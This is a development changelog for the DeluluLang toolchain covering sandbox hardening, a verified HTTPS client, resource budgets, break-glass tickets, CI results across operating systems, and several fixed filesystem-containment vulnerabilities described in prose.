- **PS-B-04 (D-V2-36)** — channel batching is NOT built: measured on the three CI runners against a rule fixed first (50 µs per effect), it fails on Linux (19.5 µs) and macOS (19.8 µs) and passes only on Windows (66.9 µs), and batching would change when an effect is observed everywhere. The Windows transport was fixed instead: one overlapped duplex pipe read directly with a real deadline on the host, direct reads and a silence watchdog in the guest. Workstation: 48.6 → 28.9 µs per effect. Writes to a guest are now bounded too. `measurements/sandbox-channel/` holds the script, the record and a manual three-OS workflow.
- Every channel frame (sandbox and broker) is written in one call instead of two.
- **Found and fixed (RW 4.23):** a Linux run report did not count the layers the guest applies to itself (Landlock, seccomp). The guest now reports them as its first request, in words the host checks against a fixed list, before the program runs; the channel is `delulu-sandbox-channel/2`.

### V2 PS-B-06: BREAK-GLASS, 2026-09-25

- **PS-B-06 (D-V2-09 owner principle; D-V2-35)** — `delulu sandbox require --break-glass-key HEX` makes the sandbox mandatory on a host (`run` without `--sandbox`, `test` and `repl` refuse). `delulu sandbox ticket` mints an Ed25519-signed ticket for one program (by the hash of its bytes), at most a day, and `run --break-glass T` spends it: banner, `break_glass` in the run report, a `break-glass` audit record, and no run if the record cannot be written. `sandbox release` needs a `policy-off` ticket. Refused tickets are recorded too. `doctor` and `sandbox status` report the policy, spent tickets, and a pinned key whose private half is still on the host.

### V2 PS-B-03: a sandbox guest with an identity of its own (Windows), 2026-09-25

- **PS-B-03 (D-V2-34)** — on Windows a `run --sandbox` guest runs as a per-run AppContainer with no capabilities: no network of any kind (the Job Object never took it away) and none of the operator's files, the state directory included. It runs from a runtime copy readable by AppContainers, and its channel moves to inherited pipes. Measured against T14 with a control and falsified by a launch without the container. A host that cannot give the identity says so and runs the guest as before; the report's `posture.identity` and `limitations` follow what was applied.
- macOS: the guest's Seatbelt profile refuses the state directory (T14), measured with a control. Linux under a subordinate uid was REMAINING_WORK 4.21 (built in PS-B-03b, above).
- `sandbox probe` proves a contained guest by a round trip on its channel; `doctor`'s identity line is read from that attempt. `DEPLOYMENT.md` gains the separate-account recipe per platform.

### V2 PS-B-05: a budget is an authority dimension, 2026-09-25

- **PS-B-05 (D-V2-08 owner direction; D-V2-33)** — memory and processor time join `⊑` as its tenth dimension (`delulu-broker/src/budget_scope.rs`): componentwise `≤`, componentwise-minimum meet, absence as the top. `grants delegate --budget mem=BYTES,cpu=SECONDS`; a delegation that names none inherits its parent's; one that names more is DL0802 with the meet. A `run --lease` is held to its node's budget (also its default; `--limits` may only ask for less). A `--broker daemon` run's root records its budget. An unreadable budget on the wire becomes the smallest, never none. Unbudgeted authorities serialize byte-identically to before.
- The Z3 model carries all ten dimensions (it modelled seven set dimensions while claiming nine): **26 obligations**, and CI now requires three model mutants to fail.
- **Fixed:** `run --sandbox` silently dropped most of `run`'s flags — `--lease` was never redeemed, `--broker daemon` got embedded custody, and even a misspelled flag or a second file was accepted. Refused now, before anything runs.
- **CI:** PS-B-01's Windows failure was a cold Python start inside the adapter's 2000 ms (measured: 4251 ms cold, 177 ms warm; CPU starvation reproduced nothing). The test driver runs `python -I -S`, started once before it is timed; `EXCHANGE_TIMEOUT` unchanged. The product's version of the problem is `REMAINING_WORK.md` 4.19 (owner).

### V2 PS-B-01: every run has a budget, 2026-09-25

- **PS-B-01 (D-V2-25 owner; D-V2-32)** — an ordinary `run` is held to 1 GiB of memory and 5 minutes of processor time unless `--limits mem=BYTES,cpu=SECONDS,wall=SECONDS` sets others; zero and unknown dimensions are refused before the run. A host watchdog samples the process every 25 ms, on every engine; a run that spends a budget is stopped with exit 1, and the run report's `outcome.stopped_by` names the dimension, the budget and the measurement. The report's `sandbox.limits` is the applied budget (was `null`). `--limits` without `--sandbox` is applied rather than refused. NE-22 and REMAINING_WORK 4.15 closed; C-06 flipped — the flooded actor mailbox is stopped at a 256 MiB budget.

### thirteen messages that printed a gap mid-sentence, 2026-09-25

- Four `explain` texts (DL1908, DL1910, DL1912, DL1913), two `run` refusals, the broker's and the checker's narrowing repairs, four plugin faults and a test message printed a run of spaces in the middle of a sentence: a line continuation whose newline had been flattened in the source. Restored; the checker's repair `reason` in `check --json` changes accordingly (snapshot re-blessed, two cases, reviewed). A gate decodes every string literal as the compiler does and fails on the shape. The one instance in an entrenched file (`crates/delulu-conform/src/lib.rs:515`) is left for the owner and named by the gate.

### V2 PS-B-02: the network client, 2026-09-25

- **PS-B-02 (D-V2-30 owner; D-V2-31)** — `http.get` fetches over verified HTTPS (reqwest over rustls, the platform trust store; TLS never implemented here, no plain-HTTP path). One host-side client serves L0 and every `--sandbox` guest; the guest has no socket and no resolver. Per request and per redirect hop: a strict URL spelling (anything a URL parser would rewrite is refused, not normalized), userinfo refused, the allowlist with its dot boundary, the name resolved once host-side, EVERY candidate address classified, special-use addresses refused unless the host was granted with `net.special=`, the checked addresses pinned with a client that cannot resolve anything itself, proxy variables ignored, the response bounded (8 MiB), 5 redirects, 30 s. NE-17 and REMAINING_WORK 4.12/4.16 closed; C-03 flipped.
- The program sees `NetErr`'s three variants only; `Refused` is opaque. The machine-readable reason is the operator's: stderr (`[egress: <code>]`), the run report's new `egress` object (L0 and `--sandbox`), and a guest's `sandbox.denied`.
- `net.special=` is carried as its own dimension (`Grants` -> `RootVal` -> the capability) instead of being merged into `net` after parsing. A leased run carries none and reaches no special-use range (fail closed).
- The special-use tables cover the IANA special-purpose registries; NAT64 and 6to4 addresses are judged by the IPv4 address they carry.
- `--sandbox` carries programs that use `Http`.
- **Fixed before release:** the CLI crate did not forward the runtime's `net` feature, so only a whole-workspace build had a client and the portable download (`--no-default-features`) would have had none. `default = ["python", "net"]`; the packaging script builds `--no-default-features --features net`; `tests/distribution.rs` pins both.
- `doctor`: a `network client` line with the platform's trust-root count; the `network enforcement` and `profile` lines corrected (the latter still said profiles "arrive with PS-A").
- Gates: feature accounting from the RESOLVED graph (`cargo metadata`), not the manifest comment; four mutants falsified (certificate checks off, proxy variables honoured, client-side redirects, a client that resolves for itself).

### V2 PS-B opens: the TLS dependency, measured first, 2026-09-20

- **D-V2-30 (owner, resolving D-NE-28)** — `reqwest` over `rustls` with an explicitly named feature set, behind a default-on `net` feature; the `cargo deny` pass taken before any code used it: 222 -> 303 distinct dependencies, 14 -> 15 licenses (`BSL-1.0`, a selectable disjunction), all four checks ok (`measurements/dependency-egress/RECORD.md`).

### V2 P3: the standard library, 2026-09-20

- **P3 (D-V2-29)** — `List` 4 -> 15 methods, `Str` 6 -> 10, and `Map[K, V]` (new, 8 methods); 23 new anchors, each with an accepting and a rejecting witness: coverage 353/353. Four deliberate refusals with their reasons (`sort` on `List[Float]`, `contains` on an opaque element, a non-scalar `Map` key, no WASM lowering). `PRIM_TABLE_VERSION` 4 -> 5.
- **MAP-PARAM-1** — `List.map`/`Secret.map` never checked their callback's parameter type, so a type error escaped to run time. **ARITY-LABEL-1** — `actuator`/`sensor`/`compute` never had the normative arity gate. Both closed as a class.

### V2 P4a: the Agent Skill, 2026-09-20

- **P4a (D-V2-28, answering D-NE-5)** — `skills/delulu/SKILL.md` and `delulu skill [--json]`, which prints the same bytes from the binary. Every command the skill teaches is derived from the binary's own `--help`, so the two cannot drift.

### V2 P2: a running program loads a plugin, 2026-09-20

- **P2 (D-V2-27)** — NE-01 closed: `root.plugin_host()` with `--grant plugin=PATH`, and the package's `[plugins] allow` hash list checked against the bytes in hand; `verify` and `load` share one load sequence; every refusal is a `PluginErr` value. RW 4.11 closed.
- A pre-existing checker panic fixed: the `deps.rs` prelude index held 2 of its 7 entries.

### V2 PS-A: the L1 process sandbox, 2026-09-20

- **PS-A (D-V2-25, D-V2-26)** — `run --sandbox` runs the program as a guest holding no authority of its own: every capability is a host-minted handle and every effect one canonical-CBOR frame the host performs under the ordinary checks (`delulu-sandbox-channel/1`). Under it, per platform: a Job Object and restricted token (Windows), a deny-default Seatbelt profile (macOS), rlimits, no-new-privs, Landlock and seccomp (Linux).
- Profiles `dev`, `contained` (default), `hostile-agent`; `--limits` may only narrow; `--mode audit`; `sandbox policy --json`. The run report carries what the host applied: `host_guarantees`, `posture`, `limitations`, `denied`. Audit records `sandbox-launch`, `channel-violation`, `sandbox-limit`, `sandbox-death`.
- Refusals rather than silent downgrades: conflicting `--sandbox` answers, sandbox-only flags without `--sandbox`, and any surface the channel cannot carry yet. Opt-in until PS-B/PS-C widen the channel (D-V2-26).

### V2 PS-0: sandbox truth, probes and the cheap hardenings, 2026-09-18

- **PS-0-01** — README, `GETTING_STARTED.md` §6 and the Book say `http.get` has no network client; `run --help`, the run label and the authority report say `--isolation process` isolates foreign code only; REMAINING_WORK 4.12–4.16.
- **PS-0-02 (D-V2-21)** — `run --report-out <path>`: the runtime writes a `command: "run"` envelope with the `sandbox` object and the outcome in every outcome; the path (and `--trace-out`) is refused inside any `fs.write` grant and opened without following a final symlink.
- **PS-0-03** — DL1408 carries its repair: `requires_human`, no edits, a reason, and the exact fallback command in the message.
- **PS-0-04** — `delulu sandbox probe [--json]`: L0–L4, each present only when every attempt for it succeeded, with the first missing prerequisite.
- **PS-0-05** — `doctor` has a `sandbox` section built on the probe (decision lines only; never a failure).
- **PS-0-06 (D-NE-29)** — Windows reserved device names, trailing dots and spaces, `:` streams, drive-relative spellings, `\\?\`/`\\.\` and UNC paths are refused at the primitive table (DL0904) and in `fs.*` grants; an embedded NUL is refused everywhere.
- **PS-0-07 (D-NE-30)** — the foreign-worker channel has a read deadline (60 s; `DELULU_FOREIGN_CALL_DEADLINE_MS` may only shorten it): a call that never returns kills the worker and is DL1409.
- **PS-0-08** — `host-capability-probe.yml` gains three dispatch-only experiments: KVM + Firecracker booted to `/init`, a differential Seatbelt probe, a restricted-token child in a Job Object.
- **PS-0-09 (D-NE-28, owner)** — special-use addresses and names are refused under `--grant net=` in every spelling (normalized, `inet_aton` forms included) and granted only by `--grant net.special=HOST`.

### V2 P1-F: P1's follow-ups, 2026-09-18

- **P1-F1 (D-V2-19)** — `unknown name` (DL0301) is no longer followed by DL0404 on the checker's own placeholder type: an inference variable born from a reported error is poisoned and not re-reported; `fn apply[F](f: F, x: Int) { f(x) }` is still DL0404.
- **P1-F2** — every `grants` and `guard` verb prints its `--json` success inside the standard envelope (existing keys unchanged, at the top level); a broker-backed sweep drives each verb.
- **P1-F3** — a flag the shared option parser knows is refused (exit 2, the unknown-option message) by every command whose `--help` does not document it; the allowlist is read from the same usage text `--help` prints, and the help now lists the flags commands already read.
- **P1-F4** — `delulu test <package-dir>` (and bare `delulu test` in a package) tests the package with all its modules, as `run` executes it; tests are reported in their own files.
- **P1-F5 (RW 6.13)** — under `--trace-effects` a filesystem record carries `resolved_path` and `scope_root` (additive; interpreter and WASM); `IoErr` is unchanged.
- **P1-F6 (D-NE-17, owner 2026-09-18)** — `delulu test --test-authority <row>`, in the manifest's `[test-authority]` syntax: the only ceiling for a file outside a package; inside one it may only narrow the package's ceiling (a wider row is DL1703 before any test runs).

### V2 phase P1: machine-contract truth, 2026-09-18

Every machine-facing promise in `docs/for-agents.md` is now true or is now named as untrue, and the
walls a first program hits are gone. **No language-semantics change**: the accepted language is
identical, and only diagnostic counts (P1-04), one message with its repair (P1-09) and additive JSON
fields (P1-02, P1-06, P1-08) moved. Findings are `NE-nn` from
`docs/archive/v1/NEXT_EVOLUTION_2026/VERIFICATION_FINDINGS.md`; tasks are `P1-nn` from
`docs/DELULULANG_V2/V2_IMPLEMENTATION_ROADMAP.md`.

#### Added

- **P1-02 — the success half of the `--json` envelope is gated.** `json_contract.rs` gained
  `every_json_success_emits_the_documented_envelope` (33 real invocations against a fixture),
  `a_report_shaped_failure_never_claims_zero_errors`, and a completeness gate that reads its own
  table so a new subcommand cannot be born unswept. It failed on **seventeen** commands when
  written (NE-05 named eight): `why` (all five emitters), `add`, `plugin build|verify|inspect`,
  `atlas` and its query verbs, `locale`, `morph`, `fmt`, `test`, `audit`, `keygen`, `sign`,
  `verify-sig`, `login`, `publish`, `deploy`, `authority --diff`, `authority <artifact>`,
  `explain`, `--version`. All now carry `command`, `schema`, `delulu_version`, `diagnostics` and
  `summary`; every pre-existing field stays where it was. **`secrets list --json` and
  `secrets set --json` accepted `--json` and ignored it** — found by the sweep, not by the finding.
- **P1-03 — `explain --json`.** The flag was accepted and then read by nothing (NE-06). It now
  answers `explain: {code, title, body, disposition, kind}` inside the envelope, `kind` naming which
  of the three registries answered. Every other unknown option is still refused with exit 2.
- **P1-05 — a repair with no edits says so, and says why.** `Repair` gained `reason`, and
  `Diagnostic::with_repair` — the one path a repair reaches a diagnostic by — now makes an editless
  repair `requires_human`. DL0502's `remove_effect_from_row` advertised `requires_human: false` with
  `edits: []` while `fix` refused it and the LSP offered it as `isPreferred` with no `edit` (NE-07);
  DL0802's broker repair did the same. A gate over the repair registry asserts `check --json`'s flags
  and `fix --dry-run --json`'s verdicts agree.
- **P1-06 — `test --json` carries its diagnostics.** A check-failed file rendered its DL diagnostics
  on **stderr** while the envelope said only `status: "check-failed"` (NE-08). The envelope now
  carries `diagnostics` (codes, byte spans, repairs), a ceiling failure gains `failure.code`,
  `summary` gains `errors`, and under `--json` nothing human-rendered goes to stderr.
- **P1-08 — `delulu authority --grants`, and `required_grants` / `requested_scopes` in JSON.** The
  report never said which `--grant` flags a program needs, and dropped the scope literals its own
  source names — in the report and in the Atlas (NE-10, NE-14). Both are additive, and both are
  labelled **requested**, never *granted*: kind is static, scope is runtime. A gate asserts every
  grant kind `crates/delulu-runtime/src/broker.rs` parses is derivable from the report;
  `exec.native` is excluded by name because a `@jit` hint must not change what the report says a
  program needs (invariant 45). `scripts/package-toolchain.sh`'s `INSTALL.txt` sentence is now true.
- **P1-12 — the `REPOSITORY_STRUCTURE.md` §5 accounting gate exists.** The document claimed *"both
  directions are now checked mechanically"* and nothing checked the markdown half (NE-12).
  `crates/delulu/tests/repository_structure.rs` reads the generated `docs/survey/survey.json` and §5,
  and carries a mutant so it cannot pass vacuously. It found `measurements/METHODOLOGY.md`
  unaccounted.

#### Changed

- **P1-04 — one overflow site, one diagnostic.** A 200-deep parenthesised expression produced **145
  errors for one cause**: 73 × `DL0210`, one per level past the cap, plus 72 × `DL0404` from the
  recovery placeholder being read as a call chain and type-checked (NE-04). It now produces **one**.
  Two mechanisms, each witnessed: the guard consumes the operand it refused, and a per-site latch
  keeps one class from reporting twice inside one construct. `DL0211/0212/0213` are gated to the same
  rule. **The cap itself and the accepted language are unchanged** — the same programs are refused.
  The core-invariance snapshot was regenerated deliberately (D-NE-3); the diff is in
  `V2_EXECUTION_LOG.md` entry P1.
- **P1-07 — bare `delulu test` inside a package targets the package.** `delulu new hello && cd hello
  && delulu test` exited 2 with "no ./tests directory here", although the scaffold's one test lives
  in `src/main.delulu` (NE-09). Outside a package the refusal is unchanged. `scripts/cli-sweep.sh`
  now asserts both directions.
- **P1-09 — `DL1603` for a `val` container over `ref` contents** now names the element that forbids
  the lift, explains why a `val` container needs `val` contents, and offers a `safe`
  `drop-val-annotation` repair (NE-02). `delulu explain DL1603` gained the case it always talked
  around. The refusal's outcome is unchanged; the closure case keeps its own shape.
- **P1-10 — `examples/guide/05_capabilities.delulu` reads its file.** It minted
  `root.fs_read("./config")` and then asked for `"./config/app.txt"`, so it took the `Err` branch
  every time and printed "no config" (NE-03) — with no diagnostic, because it is a well-typed program
  asking for a file that is not there. The rule is now stated in `delulu explain E-DL0703`,
  `docs/for-agents.md` [agents.cap-paths] and the Book Ch. 5 (with a checked sample), and
  `examples_run.rs` asserts the guide's read and write **succeed**, with a negative control.
- **P1-01 / P1-13 — documentation made true.** `docs/REMAINING_WORK.md` gained **4.11** (a program
  cannot load a plugin at run time — the flagship demo does not execute; `prim.rs:366`) and **6.13**
  (a filesystem miss does not name the capability scope: a candidate, not a gap, because `IoErr`'s
  variants are part of the accepted language). The Book Ch. 10, `STAGE6_PLUGINS_GUIDE.md`,
  `examples/plugin_shout/README.md`, `README.md` and `HANDOFF.md` now say the in-language load
  surface is a runtime stub until V2's P2. `GETTING_STARTED.md` §9 and `docs/for-agents.md` say an
  effectful single-file test needs a package `[test-authority]`, and that
  `delulu test --test-authority` does not exist (NE-13; D-NE-17 is the owner's).

#### Not done here

- **P1-11** (`[run-authority]` in `delulu.toml`) is deferred by D-V2-17: it is a new operator-side
  grant source and is ruled with the loading grant grammar in P2. Not implemented, and not documented
  as coming.

### the testing repository made public, 2026-09-17

The owner made the testing repository (`HANDOFF.md` §1.1) public; the project's final public
repository will be a different one. The language code did not change; `.github/workflows/ci.yml` did.
Documents that said the source sat in a
*private* repository, or that no public repository existed, now say what is true: the source is in a
public **testing** repository, and nothing is released (README, `HANDOFF.md`, `QUESTIONS.md`,
`REMAINING_WORK.md` 5.6, 7.5 and 7.8, the Book, `CHECKPOINT-1.0.md`, `CROSS_PLATFORM_VERIFICATION.md`).

- **The restrictions kept for cost are lifted** (owner request). CI minutes are free on a public
  repository, so: the nightly schedule now runs every job, the heavy gates included, unless the
  repository variable `NIGHTLY` is `off` (before, it ran only where `NIGHTLY` was `on`); the manual
  button defaults to `everything` (before, to the two heavy jobs); and docs-only commits no longer say
  `[skip ci]`. For every trigger and every choice other than the defaults, the same jobs run as before.
- **Public runners are larger** — 4 CPUs on Linux x64, Linux arm64 and Windows, where private ones had
  2 — which switches on an assertion CI has never run: the actor ping-pong speedup criterion. Pinned to
  4 or 8 of the development machine's CPUs it measured 0.65–1.14× against its 1.5× bar; the next run was
  the real measurement, and the prediction was wrong: run 6 (`35147900141`) passed it on all three
  4-CPU runners, and `heavy-gates` passed its first run (`CROSS_PLATFORM_VERIFICATION.md` §9).
- **`SECURITY.md`: a private reporting channel exists.** It had said the repository was not publicly
  hosted and had no disclosure inbox; the first half stopped being true. At the owner's instruction
  (the file is entrenched — `docs/design/ENTRENCHED_CHANGE_RECORD.md` has the approval and what was
  checked), GitHub's private vulnerability reporting, secret scanning and push protection were
  switched on for the testing repository, and §1 now routes reports there. The `security@` address,
  its PGP key and the other `PENDING-PUBLIC` controls stay pending for the final public repository.
- **A gate before the final public repository** (owner's instruction). `HANDOFF.md` §1 and §1.1 now
  require that, before that repository is created, added as a remote or pushed to, the owner is
  reminded of four decisions — the banned word in the history, the author e-mail in every commit, the
  CODEOWNERS placeholder, the `PENDING-PUBLIC` controls — with the suggestions recorded beside them,
  and that nothing is pushed there until he has made each one. None of the four was changed.
- **`miri-slow`'s first run did not fit its budget.** In run 6 all three crates were cancelled at 240
  minutes on the public runners, with no undefined behaviour in what they reached — `delulu-broker`
  124 of 150 tests, `delulu-syntax` 104 of 131 (still inside the test run 2 stalled in),
  `delulu-check` 30 of 237. The budget set in advance is now measured as too small; until the slow
  tests shrink under `cfg!(miri)` (REMAINING_WORK 5.6), `miri-slow` ends cancelled, the nightly's
  included.
- **Every commit is pushed to the testing repository** (owner's standing permission, recorded in
  `HANDOFF.md` §1 and §11.1): the local repository and GitHub stay in sync without a push being asked
  for each time. The final public repository's gate is unaffected.

### the first push, and what the first CI run found, 2026-09-14

The repository was pushed for the first time, to a **private** testing remote (`HANDOFF.md` §1.1),
which switched on `.github/workflows/ci.yml` after its whole life as prepared-but-unexecuted YAML. The
first run (`34830053479`) went red; this section is everything it found, and none of it is a defect
in the language. No numbered ruling covers these entries:
each was authorized by the owner on the day, in the session that made it, and is recorded in
`HANDOFF.md` §1.1.

#### Security

- **wasmtime 47.0.3 → 47.0.4** (lockfile only; `Cargo.toml` still says `"47"`). `cargo deny` failed on
  two advisories published after its last clean run (2026-08-07): **RUSTSEC-2026-0268**, a
  guest-controlled host heap allocation through WASIp3 streams, and **RUSTSEC-2026-0269**, a
  filesystem sandbox escape through trailing slashes. Both sit in WASI functionality DeluluLang never
  uses — it depends on no `wasmtime-wasi` and makes no WASI calls — but the gate blocks on any new
  advisory by design, and the patch release closes both without a reachability argument to maintain.

#### CI

- **Every Miri job had been unable to run at all.** They installed nightly and then ran a bare
  `cargo miri`, which the pin in `rust-toolchain.toml` (1.96.1) overrides — and Miri is nightly-only.
  The jobs now say `cargo +nightly miri` and install `rust-src`. The documents had said every command
  in `ci.yml` had been run by hand; this one, as written, cannot run in this tree, and it took the
  first real run to show it.
- **The nightly schedule is opt-in on a private repository.** It re-runs every job, not only the
  heavy gates, against billed minutes, so each job now skips a scheduled run unless the repository
  variable `NIGHTLY` is `on`. Pushes, pull requests and manual runs are unaffected.
- **The x86 test jobs run with `--no-fail-fast`.** Without it cargo stops at the first failing test
  binary: on the first run every x86 job reported one failure and hid whatever came after it.
- **A manual run can run the heavy jobs alone** (owner request). The *Run workflow* button now asks
  which jobs to run and defaults to `heavy`: `heavy-gates` and `miri-slow`, the two jobs no push
  runs. `heavy-gates` or `miri-slow` picks one, and `everything` is what a manual run used to do.
  Before, a manual run re-ran the whole push matrix as well, so checking those two cost a full run
  on top. Every push, pull-request and nightly run starts exactly the jobs it did before.

#### Reproducibility — two artifacts had been recorded from the development machine, not from git

- **The core-invariance snapshot counted carriage returns no checkout contains.** 58 tracked files had
  CRLF line endings on the development machine while git stores them as LF — `.gitattributes`
  normalizes what is committed, not what a tool writes to disk — and three of them were the
  depth-limit fixtures (`DL0211`/`DL0212`/`DL0213`), so the snapshot recorded byte offsets that no
  clean checkout produces. Every local run passed, because Windows and WSL read the same disk. The
  files were rewritten to their committed bytes (each checked identical to its index blob first; git
  records no change) and the snapshot re-recorded: exactly 12 `"byte"` values moved, all in those
  three cases, and each now equals what the CI runners printed.
- **The Survey mapped a file git ignores** — the packaged VS Code extension, gitignored build output —
  so every clean checkout counted one node fewer and failed the freshness gate and three `delulu
  doctor` tests. Build-output files are now excluded by extension (`EXCLUDED_FILE_EXTENSIONS`), and
  `crates/delulu-survey/tests/clean_checkout.rs` asks git which files the Survey reads that git
  ignores; it failed naming the file before the fix, and passes after it.

#### Platforms

- **macOS: the first real attempt, and its first blocker.** CI's macOS runner stopped building
  `libffi-sys` 2.3.0, which compiles the libffi it bundles (3.4.4) — and current Apple clang rejects
  that version's aarch64 assembly (`invalid CFI advance_loc expression`). No DeluluLang code ran.
  macOS now links the system libffi (`features = ["system"]`, scoped to macOS, so Windows and Linux
  build exactly as before and `Cargo.lock` is unchanged). The next run confirmed it: the whole
  workspace built, and 1,654 of 1,655 tests passed — the first DeluluLang code to run on a Mac.
- **arm64: the first execution on any ARM target.** Linux aarch64 ran all 124 test binaries — 1,649
  passed — and its only failures were the two artifacts above. In the next run it passed outright.

#### Found by the second run (`34836508713`)

- **`broker start` names a socket path the kernel cannot hold, before spawning anything.** That
  refusal — byte count, platform limit, remedy — had always existed, inside the detached daemon, whose
  output goes to `broker.log`. So on the first Mac it reached the user as "broker daemon did not come
  up within 5s". Witnessed on Linux against the old code (exactly that five-second timeout), then
  passing.
- **`broker start` creates a state directory that does not exist yet.** The daemon is spawned with it
  as its working directory, so a fresh `DELULU_STATE_DIR` failed to spawn at all — "os error 267" on
  Windows, ENOENT on Linux — unless `--guard-policy` or `--require-anchored-roots` happened to create
  it first. Found while witnessing the fix above; witnessed failing on Windows before the fix.
- **Tests that failed because of where they ran, not what they checked**, now say so instead: the
  actor speedup criterion is asserted wherever at least 4 hardware threads exist and reported as not
  measured elsewhere (2-vCPU runners measured 1.04x and 0.96x); the hardware-adapter test's Windows
  driver is Python rather than PowerShell, whose start-up on a loaded VM overran the adapter's
  deliberate 2000 ms budget; and the federation fixture uses short directory names, because one
  test's socket path came to 106 bytes against the 103 macOS allows.
- **Miri on three crates moved to a nightly/manual job, `miri-slow`.** On a 2-vCPU runner
  `delulu-broker`, `delulu-syntax` and `delulu-check` were cancelled at the 45-minute cap with no UB in
  what they had interpreted (95 of 150, 103 of 130 and 25 of 237 runnable tests respectively). None contains
  an `unsafe` block. `delulu-atlas`, `delulu-diag` and the FFI decoder, where the real `unsafe` is,
  still run on every push. The new job's 240-minute budget is not yet confirmed by a run.

#### The third run (`34841317790`)

- **macOS, Linux x86-64 and Linux arm64 green end to end** — the whole suite (1,657 tests, 0
  failed), the CLI sweep, the fuzz campaign and every other gate. REMAINING_WORK 7.1, *macOS has never
  been executed*, is closed. **Windows passed 1,646 of 1,647**: one adapter unit test failed on the
  runner because its PowerShell fake driver started too slowly for the 2000 ms exchange budget — the
  cause `hw_adapter_cli` hit in run 2 — so the adapter's unit-test drivers are Python now too.

#### The fourth run (`34844151767`)

- **Windows green end to end on CI for the first time** — 1,647 tests, 0 failed, and every gate after
  them; the Python fake drivers held. Linux x86-64 and arm64 were green again. Every operating system
  has now passed on CI, though not yet all in one run.
- **A dead-man test that measured the runner.** On the macOS runner
  `a_beaten_lease_is_never_revoked` — a 120 ms lease beaten every 20 ms — found its lease revoked: the
  runner had left the test's thread unscheduled for more than 100 ms, so the lease really had missed
  its heartbeat and the watchdog was right. Reproduced by starving the thread on the development
  machine (5 of 8 starved runs failed with CI's exact message; 25 of 25 idle runs passed). The test
  now judges each revocation against the gap its thread actually left: a watchdog that reports the
  lease unbeaten for longer than that fails it at once — a mutant firing 200 ms early does, and passes
  every other device test — while a revocation the gap explains restarts the drive on a fresh broker,
  and ten seconds without one clean drive fails as *not measured*. A longer sleep between beats was
  measured and rejected (it shrinks the stall a drive survives from about 100 ms to 60–70 ms), and so
  was the stepped clock, which never runs the wall-clock watchdog.

#### The fifth run (`34849980129`)

- **The first run with no failures** — every job green, all three operating systems in one run:
  1,657 tests on macOS and on Linux (x86-64 and arm64) and 1,647 on Windows, which compiles ten
  platform-gated tests fewer; 0 failed anywhere; the CLI sweep, the fuzz campaign, conformance,
  clippy, `cargo deny`, the editor, the formal models and Miri on atlas, diag and the FFI decoder. The
  dead-man test fixed after run 4 passed on every platform. REMAINING_WORK 7.2 is closed.

### containment + deployment hardening, 2026-08-10

Full record: `docs/design/PRODUCTION_READINESS_2026-08-10.md`. Nothing here widens what a package can
do to your system, so no major bump is implied (Constitution invariant 10).

#### Security — filesystem containment, the Guard, and the dependency pin

- **A dangling symlink escaped filesystem containment** (`SYMLINK-DANGLE-1`, high). `canonicalize`
  fails identically for "absent name" and "broken link", so the nearest-existing-ancestor walk
  re-appended the link's own name as a plain component; the containment check passed and the write
  then followed the link out of the grant. Unlike the hardlink boundary this **is**
  workspace-deliverable (git stores a symlink as a path string). One fix covers all three surfaces
  that share the helper: runtime filesystem ops, capability minting, and the WASM host.
- **A guard seal written the natural way gated nothing, and reported `ok`** (`GUARD-SPELL-1`, high).
  `fs_read`/`fs_write` rules are matched against the runtime's *resolved absolute* path, so
  `guard policy set "fs_write:./out/secret.txt" sealed` stored a rule that could never fire. Rules
  that cannot match are now refused at set time (`DL0904`), and pattern and argument pass through one
  normalizer. This also closes the previously-deferred `effect:<typo>` dead-pattern footgun.
- **A dependency's authority pin was escapable by spelling** (`DEPPIN-LEX-1`). `data/../../outside`
  passed a prefix test that `../outside` failed. The pin comparison now resolves `.` and `..`.
- **Strict root-issuance mode failed OPEN on an unreadable policy** (`ROOTPOLICY-1`). A truncated
  `root_policy.json` read as "legacy", silently disabling the DISC-1 gate. It now poisons both doors
  while the daemon keeps serving (so revoke and e-stop still work), and the file is written atomically.
- **A relative `PATH` entry re-opened the planted-binary hole** (`SERVERPATH-REL-1`) in the VS Code
  extension's server lookup. Relative `PATH` entries are skipped.

#### Robustness — a valid program could abort the host

- **Deep value teardown recursed the native stack** (`INTERP-DROP-1`). `MAX_DEPTH` bounds *call*
  depth; nothing bounded *data* depth, so a 5,000,000-deep recursive value aborted the process
  *after* the program had finished — violating `ref.rule.runtime.faults-are-diagnostics`. Teardown is
  now iterative (the destructor lives on the variant payload, so depth becomes breadth).

#### Deployment — strict anchored-root mode is now usable, recorded, and checkable

- **`grants certify` refuses a relative filesystem scope** (`CERT-SCOPE-REL-1`). A relative scope
  named a location only the signing machine could mean, so the credential adopted cleanly and then
  failed every delegation with `DL0802`. Refused at mint time, with the absolute form given.
- **The DISC-1 refusal reports itself correctly** (`DL1421-RENDER-1`). It surfaced as
  `DL1401 broker unreachable`; `broker_client`'s hand-written code list had drifted by exactly one
  entry. The list is gone — the diagnostic registry decides.
- **`grants certify` usage now lists `--fs-read`/`--fs-write`/`--net`**, which it always accepted.
- **The broker records its effective root-issuance mode** in the hash-chained audit log at every
  start. A same-uid downgrade cannot be prevented, but it can no longer be quiet.
- **`delulu doctor` reports a `security posture` section** — root-issuance mode, anchor-key custody,
  and whether the filesystem enforces owner-only permissions at all.
- **`delulu doctor` now reads the broker's own state directory** (`DOCTOR-STATEDIR-1`). It ignored
  `DELULU_STATE_DIR`, so an isolated broker got a confident report about a different store — the
  "reads the wrong store" class F-CUSTODY-2 fixed for `delulu audit` and nobody fixed here.
- **New: [`docs/DEPLOYMENT.md`](docs/DEPLOYMENT.md)** — three deployment tiers, what each is actually
  worth, how to verify it, honest platform status, and the recorded ruling on why strict mode is not
  yet the default.

### production-readiness pass, 2026-08-09

#### Maintenance — replace a deprecated wasmtime API, no behavior change

- The plugin sandbox disables guest backtraces on Windows to avoid a wasmtime host fastfail
  (`crates/delulu-wasm/src/limits.rs`). wasmtime 47 deprecated `Config::wasm_backtrace`; per
  wasmtime's own documentation `wasm_backtrace(false)` is exactly `wasm_backtrace_max_frames(None)`
  — the same field set to the same value — so the call was swapped with **no behavior change** (not
  an authority widening; no ruling required). The deprecation warning is eliminated;
  `clippy --workspace --all-targets` is clean on Linux and `clippy -p delulu-wasm` clean on Windows.

#### Security/robustness — the hardware adapter fails closed on a misframed stream

- The line-protocol hardware adapter (`crates/delulu-runtime/src/adapter.rs`) assumed exactly one
  reply line per command but did not enforce it. An untrusted adapter that emitted an **extra** line
  per command left it buffered in the reader channel; the next command then read that stale line as
  its own reply — an off-by-one reply desync, silently, with no poisoning. That is the half-open
  hazard the module's rule 3 exists to forbid ("a reply must never be attributed to the wrong
  command"), reached via an extra line rather than a late one — rule 3 had only closed the timeout
